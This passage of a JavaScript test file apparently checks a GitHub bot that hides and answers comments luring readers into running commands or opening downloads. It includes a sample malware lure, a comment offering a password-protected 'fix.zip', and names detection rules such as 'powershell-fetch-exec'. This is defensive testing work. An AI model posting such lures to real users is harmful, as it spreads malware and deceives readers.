    assert.ok(summary.includes(GUARD_RUN) && summary.includes(`${URL_OF}#issuecomment-1`))
    noText(summary.replace(`${URL_OF}#issuecomment-1`, ''), 'the summary')
    const lure = await guarded(discussionComment('Here is the fix: https://github.com/user-attachments/files/1/fix.zip\npassword: 2025'))
    assert.match(lure.calls[2][1].body, /asked readers to open a password-protected download, or a download offered as a fix\. Do not open it\./)
    assert.match(lure.calls[2][1].body, /If you already opened it/)
    noText(lure.calls[2][1].body, 'the reply')
    const closed = await guarded(issue(CRADLE), { label: true })
    assert.match(closed.calls[4][1].body, /This issue was closed automatically because its text asked readers to run a command/)
    const talk = await guarded(discussion(CRADLE), { label: true })
    assert.match(talk.calls[4][1].body, /This discussion was closed automatically because its text/)
  }],

  ['the owner, members, collaborators and the named bots are never judged: no issue, discussion or comment of theirs is closed, labelled, hidden or replied to', async () => {
    for (const who of [author('OWNER'), author('MEMBER'), author('COLLABORATOR'), author('member'), ...GUARD_SKIPPED_BOTS.map(login => author('NONE', login))]) {
      for (const event of [issueComment(CRADLE, { who }), pullComment(CRADLE, { who }), issue(CRADLE, { who }), discussion(CRADLE, { who }), discussionComment(CRADLE, { who })]) {
        assert.deepEqual((await guarded(event)).names(), [], `${event.eventName} ${JSON.stringify(who)}`)
      }
    }
    for (const who of [author('CONTRIBUTOR'), author('FIRST_TIME_CONTRIBUTOR'), author('FIRST_TIMER'), author('NONE', 'other[bot]'), { user: { login: 'someone' } }]) {
      assert.ok((await guarded(issueComment(CRADLE, { who }))).names().includes('minimizeComment'), JSON.stringify(who))
    }
  }],

  ['clean text, and events or actions it does not judge, call nothing; an issues event naming a pull request is refused', async () => {
    const cases = [
      issueComment('why does iex fail here?'),
      pullComment('why does iex fail here?'),
      issueComment(CRADLE, { change: { action: 'deleted' } }),
      issue(CRADLE, { change: { action: 'closed' } }),
      issue(CRADLE, { more: { pull_request: { url: 'https://api.github.com/x' } } }),
      context('workflow_dispatch', { inputs: { text: CRADLE } }),
      context('pull_request_review_comment', { action: 'created', comment: { body: CRADLE, ...author() } }),
      context('pull_request', { action: 'opened', pull_request: { body: CRADLE, ...author() } }),
    ]
    for (const event of cases) assert.deepEqual((await guarded(event)).names(), [], `${event.eventName} ${event.payload.action}`)
  }],

  ['a refused call is named in the summary and fails the run, the other steps still tried', async () => {
    const refused = [403, 'Resource not accessible by integration']
    const s = await guarded(pullComment(CRADLE), { fail: { minimizeComment: refused, 'issues.createComment': refused } })
    assert.deepEqual(s.names(), ['issues.listComments', 'minimizeComment', 'issues.createComment'])
    const summary = s.summary.join('\n')
    assert.match(summary, /hide the comment: failed: 403 Resource not accessible by integration \(a pull request's conversation needs pull-requests: write/)
    assert.match(summary, /reply: failed: 403/)
    assert.equal(s.failed.length, 1)
  }],

  ['the dry run: the findings in the summary, nothing called, no text of it', async () => {
    const s = stand()
    await guardDryRun({ context: context('workflow_dispatch', { inputs: { text: CRADLE } }), core: s.core })
    const summary = s.summary.join('\n')
    assert.match(summary, /Flagged: download-and-run\./)
    assert.match(summary, /download-and-run: powershell-fetch-exec/)
    noText(summary.replace(/powershell-fetch-exec|download-and-run/g, ''), 'the summary')
    assert.deepEqual(s.names(), [])
    const clean = stand()
    await guardDryRun({ context: context('workflow_dispatch', { inputs: { text: 'npm i x' } }), core: clean.core })
    assert.match(clean.summary.join('\n'), /Nothing flagged\./)
  }],

  ['each reply is fixed words: the marker first, cc the owner last, for every kind and class', () => {
    for (const kind of ['issue-comment', 'discussion-comment', 'issue', 'discussion']) {
      for (const cls of [GUARD_RUN, GUARD_LURE]) {
        const body = guardReplyBody({ kind, nodeId: 'X_1' }, [{ class: cls, rule: RULES[cls][0] }])
        const lines = body.split('\n')
        assert.equal(lines[0], GUARD_MARKER)
        assert.equal(lines[1], '<!-- comment-guard-subject: X_1 -->')
        assert.equal(lines[lines.length - 1], `cc ${GUARD_NOTIFY}`)
        assert.ok(!body.includes('undefined'))
      }
    }
    assert.match(guardReplyBody({ kind: 'issue-comment', nodeId: 'bad id <x>' }, [{ class: GUARD_RUN, rule: 'paste-lure' }]), /comment-guard-subject: unknown/)
  }],

  ['the permission test\'s check refuses all but the owner\'s comment on a closed pull request here, reading only', async () => {
    const elsewhere = 'https://github.com/someone/claude-code-self-tools/pull/9#issuecomment-1234'
    const refusals = [
      ['no URL', dispatch(''), {}],
      ['an issue\'s comment', dispatch('https://github.com/moefingers/claude-code-self-tools/issues/9#issuecomment-1234'), {}],
      ['a discussion\'s comment', dispatch('https://github.com/moefingers/claude-code-self-tools/discussions/3#discussioncomment-4'), {}],
      ['a pull request, not a comment', dispatch('https://github.com/moefingers/claude-code-self-tools/pull/9'), {}],
      ['a review comment', dispatch('https://github.com/moefingers/claude-code-self-tools/pull/9#discussion_r1234'), {}],
      ['another repository', dispatch(elsewhere), {}],
      ['text around the URL', dispatch(`${TEST_URL_OK} please`), {}],
      ['another host', dispatch(TEST_URL_OK.replace('github.com', 'github.com.example.invalid')), {}],
      ['an event that names no owner', { ...dispatch(TEST_URL_OK), payload: { inputs: { comment_url: TEST_URL_OK } } }, {}],
      ['a comment that is not there', dispatch(TEST_URL_OK), { pull: CLOSED_PULL }],
      ['a comment in another conversation', dispatch(TEST_URL_OK), { comment: { ...OWNER_COMMENT, issue_url: 'https://api.github.com/repos/moefingers/claude-code-self-tools/issues/10' }, pull: CLOSED_PULL }],
      ['a comment by someone else', dispatch(TEST_URL_OK), { comment: { ...OWNER_COMMENT, user: { login: 'someone' }, author_association: 'NONE' }, pull: CLOSED_PULL }],
      ['a comment by the owner\'s login, not as OWNER', dispatch(TEST_URL_OK), { comment: { ...OWNER_COMMENT, author_association: 'COLLABORATOR' }, pull: CLOSED_PULL }],
      ['an open pull request', dispatch(TEST_URL_OK), { comment: OWNER_COMMENT, pull: { number: 9, state: 'open' } }],
      ['a pull request that is not there', dispatch(TEST_URL_OK), { comment: OWNER_COMMENT }],
    ]
    for (const [what, event, options] of refusals) {
      const s = stand(options)
      assert.equal(await permissionCheck({ github: s.github, context: event, core: s.core }), null, what)
      assert.equal(s.failed.length, 1, what)
      assert.deepEqual(s.outputs, {}, what)
      assert.ok(s.names().every(name => ['issues.getComment', 'pulls.get'].includes(name)), `${what}: ${s.names()}`)
    }
    const s = stand({ comment: OWNER_COMMENT, pull: CLOSED_PULL })
    assert.deepEqual(await permissionCheck({ github: s.github, context: dispatch(TEST_URL_OK), core: s.core }), { comment: 'IC_owner01', thread: 9 })
    assert.deepEqual(s.names(), ['issues.getComment', 'pulls.get'])
    assert.deepEqual(s.calls[0][1], { ...REPO, comment_id: 1234 })
    assert.deepEqual(s.calls[1][1], { ...REPO, pull_number: 9 })
    assert.deepEqual(s.outputs, { comment: 'IC_owner01', thread: '9' })
    assert.deepEqual(s.failed, [])
  }],

  ['the permission test\'s job: hide and show the comment, one reply hidden as outdated, each answer in the summary, nothing deleted', async () => {
    const run = async (options, env = TEST_ENV) => {
      const s = stand(options)
      await permissionTest({ github: s.github, context: dispatch(TEST_URL_OK), core: s.core, job: 'issues: write alone', env })
      return s
    }
    const all = await run({})
    assert.deepEqual(all.names(), ['minimizeComment', 'unminimizeComment', 'issues.createComment', 'minimizeComment'])
    assert.deepEqual(all.calls[0][1], { id: 'IC_owner01', classifier: 'SPAM' })
    assert.deepEqual(all.calls[1][1], { id: 'IC_owner01' })
    assert.deepEqual(all.calls[2][1], { ...REPO, issue_number: 9, body: testReplyBody('issues: write alone') })
    assert.deepEqual(all.calls[3][1], { id: 'IC_reply01', classifier: 'OUTDATED' })
    assert.ok(all.calls[2][1].body.startsWith(`${TEST_MARKER}\nThis is the comment guard's permission test, from its job with issues: write alone.`))
    assert.ok(!all.calls[2][1].body.includes('@'))
    assert.deepEqual(all.summary.slice(2), ['hide the comment (SPAM) | allowed', 'show the comment again | allowed', 'post the reply | allowed', 'hide the reply (OUTDATED) | allowed'])
    assert.deepEqual(all.failed, [])
    const refused = [403, 'Resource not accessible by integration']
    const noHide = await run({ fail: { minimizeComment: refused } })
    assert.deepEqual(noHide.names(), ['minimizeComment', 'issues.createComment', 'minimizeComment'])
    assert.match(noHide.summary.join('\n'), /hide the comment \(SPAM\) \| refused: 403 Resource not accessible by integration\nshow the comment again \| not tried: it was not hidden/)
    assert.deepEqual(noHide.failed, ['permission test: a reply is still in view; hide it by hand'])
    assert.deepEqual(noHide.outputs, { left: 'IC_reply01' })
    const noReply = await run({ fail: { 'issues.createComment': refused } })
    assert.deepEqual(noReply.names(), ['minimizeComment', 'unminimizeComment', 'issues.createComment'])
    assert.match(noReply.summary.join('\n'), /hide the reply \(OUTDATED\) \| not tried: there is no reply/)
    assert.deepEqual(noReply.failed, [])
    const stuck = await run({ fail: { unminimizeComment: [502, 'Bad Gateway'] } })
    assert.deepEqual(stuck.failed, ['permission test: the comment is still hidden; show it again by hand'])
    const outdatedRefused = await run({ fail: { minimizeComment: args => (args.classifier === 'OUTDATED' ? refused : undefined) } })
    assert.deepEqual(outdatedRefused.names(), ['minimizeComment', 'unminimizeComment', 'issues.createComment', 'minimizeComment'])
    assert.deepEqual(outdatedRefused.failed, ['permission test: a reply is still in view; hide it by hand'])
    assert.deepEqual(outdatedRefused.outputs, { left: 'IC_reply01' })
    assert.deepEqual(all.outputs, {}, 'a job that hid its reply leaves none for the next')
    // The second job, given the first job's reply left in view, hides that one too, and nothing else more.
    const second = await run({}, { ...TEST_ENV, GUARD_TEST_LEFT: 'IC_left01' })
    assert.deepEqual(second.names(), ['minimizeComment', 'unminimizeComment', 'issues.createComment', 'minimizeComment', 'minimizeComment'])
    assert.deepEqual(second.calls[4][1], { id: 'IC_left01', classifier: 'OUTDATED' })
    assert.match(second.summary.join('\n'), /hide the first job's reply \(OUTDATED\) \| allowed/)
    assert.deepEqual(second.failed, [])
    const secondRefused = await run({ fail: { minimizeComment: args => (args.id === 'IC_left01' ? refused : undefined) } }, { ...TEST_ENV, GUARD_TEST_LEFT: 'IC_left01' })
    assert.deepEqual(secondRefused.failed, ['permission test: a reply is still in view; hide it by hand'])
    const badLeft = await run({}, { ...TEST_ENV, GUARD_TEST_LEFT: 'IC left; x' })
    assert.equal(badLeft.names().length, 4, 'a left value that is no node id is not acted on')
    for (const env of [{}, { GUARD_TEST_COMMENT: 'IC x', GUARD_TEST_THREAD: '9' }, { GUARD_TEST_COMMENT: 'IC_owner01', GUARD_TEST_THREAD: '9; 10' }]) {
      const bad = await run({}, env)
      assert.deepEqual(bad.names(), [], JSON.stringify(env))
      assert.equal(bad.failed.length, 1)
    }
    for (const s of [all, noHide, noReply, stuck, outdatedRefused, second, secondRefused, badLeft]) assert.ok(s.names().every(name => !/delete|remove/i.test(name)))
  }],
]
